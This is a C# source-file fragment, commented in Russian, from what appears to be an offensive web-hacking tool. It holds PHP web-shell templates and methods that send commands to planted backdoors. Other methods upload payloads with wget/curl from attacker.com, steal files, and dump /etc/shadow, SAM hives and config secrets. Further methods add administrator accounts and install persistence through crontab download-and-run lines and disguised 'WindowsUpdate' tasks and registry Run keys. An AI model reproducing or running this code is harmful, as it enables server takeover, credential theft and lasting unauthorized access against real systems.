        private string GetSimplePHPShell()
        {
            return @"<?php
echo '<pre>';
system($_GET['c']);
echo '</pre>';
?>";
        }

        private string GetBackdoorPHP()
        {
            return @"<?php
$cmd = $_POST['cmd'] ?? $_GET['cmd'] ?? '';
if ($cmd) {
    echo '<pre>';
    system($cmd);
    echo '</pre>';
}
?>";
        }

        private string GetR57Shell()
        {
            return @"<?php
// r57 shell
session_start();
error_reporting(0);
$cwd = getcwd();
if(isset($_POST['cmd'])) {
    echo '<pre>';
    system($_POST['cmd']);
    echo '</pre>';
}
?>";
        }

        private string GetC99Shell()
        {
            return @"<?php
// c99 shell
if(isset($_REQUEST['cmd'])) {
    echo '<pre>';
    system($_REQUEST['cmd']);
    echo '</pre>';
}
?>";
        }

        // ==================== БЕКДОР ====================
        public async Task<BackdoorCommandResult> ExecuteBackdoorCommand(string backdoorUrl, string command)
        {
            OnAttackProgress?.Invoke($"🔌 Выполняем команду на бекдоре: {command}");
            
            var result = new BackdoorCommandResult
            {
                Command = command,
                Success = false
            };

            try
            {
                var startTime = DateTime.Now;

                // Пробуем разные методы
                var methods = new (string, Func<Task<string>>)[]
                {
                    ("GET", async () => await _httpClient.GetStringAsync($"{backdoorUrl}?cmd={Uri.EscapeDataString(command)}")),
                    ("POST", async () =>
                    {
                        var data = new Dictionary<string, string> { { "cmd", command } };
                        var response = await _httpClient.PostAsync(backdoorUrl, new FormUrlEncodedContent(data));
                        return await response.Content.ReadAsStringAsync();
                    }),
                    ("POST-json", async () =>
                    {
                        var json = System.Text.Json.JsonSerializer.Serialize(new { cmd = command });
                        var content = new StringContent(json, Encoding.UTF8, "application/json");
                        var response = await _httpClient.PostAsync(backdoorUrl, content);
                        return await response.Content.ReadAsStringAsync();
                    })
                };

                foreach (var (method, func) in methods)
                {
                    try
                    {
                        var output = await func();
                        var endTime = DateTime.Now;
                        
                        result.Output = output;
                        result.ExecutionTime = (endTime - startTime).TotalSeconds;
                        result.Success = true;
                        result.Error = null;

                        // Сохраняем результат
                        var cmdPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Backdoors", 
                            $"backdoor_{DateTime.Now:yyyyMMddHHmmss}.txt");
                        Directory.CreateDirectory(Path.GetDirectoryName(cmdPath));
                        File.AppendAllText(cmdPath, 
                            $"Time: {DateTime.Now}\nURL: {backdoorUrl}\nCommand: {command}\nMethod: {method}\nOutput:\n{output}\n\n{new string('-', 80)}\n");

                        OnAttackProgress?.Invoke($"✅ Команда выполнена через {method}");
                        break;
                    }
                    catch (Exception ex)
                    {
                        result.Error = ex.Message;
                    }
                }

                if (result.Success)
                {
                    HackedData.Add(new HackedData
                    {
                        Type = "BACKDOOR",
                        Data = $"Command: {command}\nOutput: {result.Output?.Substring(0, Math.Min(200, result.Output?.Length ?? 0))}",
                        Source = backdoorUrl,
                        Time = DateTime.Now
                    });
                }

                return result;
            }
            catch (Exception ex)
            {
                result.Error = ex.Message;
                result.Output = null;
                result.Success = false;
                return result;
            }
        }

        // ==================== ЗАГРУЗКА ФАЙЛОВ ЧЕРЕЗ БЕКДОР ====================
        public async Task<bool> UploadFileViaBackdoor(string backdoorUrl, string localFilePath, string remotePath)
        {
            try
            {
                OnAttackProgress?.Invoke($"📤 Загружаем файл {localFilePath} на сервер через бекдор");

                if (!File.Exists(localFilePath))
                {
                    OnAttackProgress?.Invoke($"❌ Файл не найден: {localFilePath}");
                    return false;
                }

                var fileContent = File.ReadAllText(localFilePath);
                var fileName = Path.GetFileName(localFilePath);
                
                // Пробуем разные методы загрузки
                var commands = new[]
                {
                    $"echo '{fileContent}' > {remotePath}/{fileName}",
                    $"cat > {remotePath}/{fileName} << 'EOF'\n{fileContent}\nEOF",
                    $"wget -O {remotePath}/{fileName} http://attacker.com/{fileName}",
                    $"curl -o {remotePath}/{fileName} http://attacker.com/{fileName}"
                };

                foreach (var cmd in commands)
                {
                    var result = await ExecuteBackdoorCommand(backdoorUrl, cmd);
                    if (result.Success && !result.Output.Contains("error"))
                    {
                        OnAttackProgress?.Invoke($"✅ Файл загружен через команду: {cmd}");
                        
                        // Проверяем что файл загрузился
                        var checkResult = await ExecuteBackdoorCommand(backdoorUrl, $"ls -la {remotePath}/{fileName}");
                        if (checkResult.Success && checkResult.Output.Contains(fileName))
                        {
                            OnAttackProgress?.Invoke($"✅ Файл подтвержден на сервере");
                            return true;
                        }
                    }
                }

                return false;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка загрузки: {ex.Message}");
                return false;
            }
        }

        // ==================== СКАЧИВАНИЕ ФАЙЛОВ ЧЕРЕЗ БЕКДОР ====================
        public async Task<string> DownloadFileViaBackdoor(string backdoorUrl, string remoteFilePath)
        {
            try
            {
                OnAttackProgress?.Invoke($"📥 Скачиваем файл {remoteFilePath} с сервера");

                var commands = new[]
                {
                    $"cat {remoteFilePath}",
                    $"base64 -w0 {remoteFilePath}",
                    $"xxd -p {remoteFilePath}"
                };

                foreach (var cmd in commands)
                {
                    var result = await ExecuteBackdoorCommand(backdoorUrl, cmd);
                    if (result.Success && !string.IsNullOrWhiteSpace(result.Output))
                    {
                        OnAttackProgress?.Invoke($"✅ Файл получен ({result.Output.Length} байт)");
                        
                        var localPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Downloads", 
                            $"{Path.GetFileName(remoteFilePath)}_{DateTime.Now:yyyyMMddHHmmss}");
                        Directory.CreateDirectory(Path.GetDirectoryName(localPath));
                        File.WriteAllText(localPath, result.Output);
                        
                        OnAttackProgress?.Invoke($"💾 Файл сохранен: {localPath}");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "DOWNLOAD",
                            Data = $"Downloaded: {remoteFilePath}",
                            Source = backdoorUrl,
                            Time = DateTime.Now,
                            FilePath = localPath
                        });
                        
                        return localPath;
                    }
                }

                return null;
            }
            catch (Exception ex)
            {
                OnAttackProgress?.Invoke($"❌ Ошибка скачивания: {ex.Message}");
                return null;
            }
        }

        // ==================== ПОВЫШЕНИЕ ПРИВИЛЕГИЙ ====================
        public async Task<bool> PrivilegeEscalation(string backdoorUrl)
        {
            OnAttackProgress?.Invoke($"👑 Пытаемся повысить привилегии...");

            var commands = new[]
            {
                // Linux
                "sudo -l",
                "sudo su",
                "sudo -u root whoami",
                "find / -perm -4000 2>/dev/null",
                "cat /etc/shadow",
                "cat /etc/passwd",
                "uname -a",
                
                // Windows
                "whoami /priv",
                "net localgroup administrators",
                "systeminfo",
                "wmic qfe get Caption,Description,HotFixID,InstalledOn"
            };

            foreach (var cmd in commands)
            {
                var result = await ExecuteBackdoorCommand(backdoorUrl, cmd);
                if (result.Success)
                {
                    OnAttackProgress?.Invoke($"📝 Результат {cmd}: {result.Output?.Substring(0, Math.Min(100, result.Output?.Length ?? 0))}");
                    
                    if (result.Output?.Contains("root") == true || 
                        result.Output?.Contains("SYSTEM") == true ||
                        result.Output?.Contains("Administrator") == true)
                    {
                        OnAttackProgress?.Invoke($"🔥 Найдена возможность повышения!");
                        
                        HackedData.Add(new HackedData
                        {
                            Type = "PRIVESC",
                            Data = $"Potential privesc with: {cmd}",
                            Source = backdoorUrl,
                            Time = DateTime.Now
                        });
                        
                        return true;
                    }
                }
            }

            return false;
        }

        // ==================== ДОБАВЛЕНИЕ ПОЛЬЗОВАТЕЛЯ ====================
        public async Task<bool> AddUser(string backdoorUrl, string username, string password)
        {
            OnAttackProgress?.Invoke($"👤 Добавляем пользователя {username}...");

            var commands = new[]
            {
                // Linux
                $"useradd {username} && echo '{username}:{password}' | chpasswd",
                $"useradd -m {username} && echo '{username}:{password}' | chpasswd",
                $"adduser {username} --gecos '' --disabled-password && echo '{username}:{password}' | chpasswd",
                $"useradd -g root {username} && echo '{username}:{password}' | chpasswd",
                
                // Windows
                $"net user {username} {password} /add",
                $"net localgroup administrators {username} /add"
            };

            foreach (var cmd in commands)
            {
                var result = await ExecuteBackdoorCommand(backdoorUrl, cmd);
                if (result.Success && !result.Output?.Contains("error") == true)
                {
                    OnAttackProgress?.Invoke($"✅ Пользователь {username} добавлен");
                    
                    HackedData.Add(new HackedData
                    {
                        Type = "USERADD",
                        Data = $"Added user {username}:{password}",
                        Source = backdoorUrl,
                        Time = DateTime.Now
                    });
                    
                    return true;
                }
            }

            return false;
        }

        // ==================== ДАМП ПАРОЛЕЙ ====================
        public async Task<bool> DumpPasswords(string backdoorUrl)
        {
            OnAttackProgress?.Invoke($"🔐 Дамп паролей...");

            var commands = new[]
            {
                // Linux
                "cat /etc/passwd",
                "cat /etc/shadow",
                "cat /etc/shadow-",
                "cat /etc/security/opasswd",
                "cat ~/.bash_history",
                "cat ~/.mysql_history",
                "cat ~/.psql_history",
                
                // Windows
                "type C:\\Windows\\System32\\config\\SAM",
                "type C:\\Windows\\System32\\config\\SYSTEM",
                "type C:\\Windows\\repair\\SAM",
                "type C:\\Windows\\repair\\SYSTEM",
                "type C:\\Windows\\System32\\drivers\\etc\\hosts",
                
                // Конфиги
                "find / -name wp-config.php 2>/dev/null",
                "find / -name config.php 2>/dev/null",
                "find / -name .env 2>/dev/null",
                "find / -name *.sql 2>/dev/null"
            };

            var allResults = new StringBuilder();

            foreach (var cmd in commands)
            {
                var result = await ExecuteBackdoorCommand(backdoorUrl, cmd);
                if (result.Success && !string.IsNullOrWhiteSpace(result.Output))
                {
                    OnAttackProgress?.Invoke($"✅ Найдены данные в {cmd}");
                    allResults.AppendLine($"=== {cmd} ===\n{result.Output}\n");
                }
            }

            if (allResults.Length > 0)
            {
                var dumpPath = Path.Combine(Directory.GetCurrentDirectory(), "Loot", "Credentials", 
                    $"password_dump_{DateTime.Now:yyyyMMddHHmmss}.txt");
                Directory.CreateDirectory(Path.GetDirectoryName(dumpPath));
                File.WriteAllText(dumpPath, allResults.ToString());
                
                OnAttackProgress?.Invoke($"💾 Дамп сохранен: {dumpPath}");
                
                HackedData.Add(new HackedData
                {
                    Type = "PASSWORDS",
                    Data = "Password dump completed",
                    Source = backdoorUrl,
                    Time = DateTime.Now,
                    FilePath = dumpPath
                });
                
                return true;
            }

            return false;
        }

        // ==================== ПЕРСИСТЕНТНОСТЬ ====================
        public async Task<bool> InstallPersistence(string backdoorUrl)
        {
            OnAttackProgress?.Invoke($"🔄 Устанавливаем персистентность...");

            var commands = new[]
            {
                // Linux
                "echo '@reboot root wget -O /tmp/backdoor.sh http://attacker.com/backdoor.sh && bash /tmp/backdoor.sh' >> /etc/crontab",
                "echo '* * * * * root wget -O /tmp/backdoor.sh http://attacker.com/backdoor.sh && bash /tmp/backdoor.sh' >> /etc/crontab",
                "cp /bin/bash /tmp/.bash && chmod +s /tmp/.bash",
                
                // Windows
                "schtasks /create /tn \"WindowsUpdate\" /tr \"C:\\Windows\\Temp\\backdoor.exe\" /sc minute /mo 1",
                "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsUpdate /t REG_SZ /d \"C:\\Windows\\Temp\\backdoor.exe\""
            };

            foreach (var cmd in commands)
            {
                var result = await ExecuteBackdoorCommand(backdoorUrl, cmd);
                if (result.Success)
                {
                    OnAttackProgress?.Invoke($"✅ Персистентность установлена: {cmd}");
                    
                    HackedData.Add(new HackedData
                    {
                        Type = "PERSISTENCE",
                        Data = $"Installed: {cmd}",
                        Source = backdoorUrl,
                        Time = DateTime.Now
                    });
                    
                    return true;
                }
            }

            return false;
        }

        // ==================== ВСПОМОГАТЕЛЬНЫЕ ====================
        private bool IsBase64String(string s)
        {
            if (string.IsNullOrEmpty(s)) return false;
            s = s.Trim();
            return (s.Length % 4 == 0) && Regex.IsMatch(s, @"^[a-zA-Z0-9\+/]*={0,2}$", RegexOptions.None);
        }

        public string GetStats()
        {
            return $"Атаки: {TotalAttacks}, Успешно: {SuccessfulAttacks}, Данных: {HackedData.Count}, Шеллов: {UploadedShells.Count}, Бекдоров: {ActiveBackdoors.Count}";
        }

        public void Stop()
        {
            _cts?.Cancel();
            OnLog?.Invoke("⛔ Сканирование остановлено");
        }
    }

    // ==================== КЛАССЫ ДАННЫХ ====================
    public class FormInfo
    {
        public string Action { get; set; }
        public string Method { get; set; }
        public List<InputInfo> Inputs { get; set; } = new List<InputInfo>();
        public List<TextareaInfo> Textareas { get; set; } = new List<TextareaInfo>();
        public List<SelectInfo> Selects { get; set; } = new List<SelectInfo>();
        public List<ButtonInfo> Buttons { get; set; } = new List<ButtonInfo>();
        public string FullHtml { get; set; }
        public string PageUrl { get; set; }
    }

    public class InputInfo
    {
        public string Name { get; set; }
        public string Type { get; set; }
        public string Value { get; set; }
    }

    public class TextareaInfo
    {
        public string Name { get; set; }
    }

    public class SelectInfo
    {
        public string Name { get; set; }
    }

    public class ButtonInfo
    {
        public string Name { get; set; }
    }

    public class BackdoorCommandResult
    {
        public string Command { get; set; }
        public string Output { get; set; }
        public string Error { get; set; }
        public int ExitCode { get; set; }
        public double ExecutionTime { get; set; }
        public bool Success { get; set; }
        public string NewDirectory { get; set; }
        public List<string> Files { get; set; } = new List<string>();
    }
}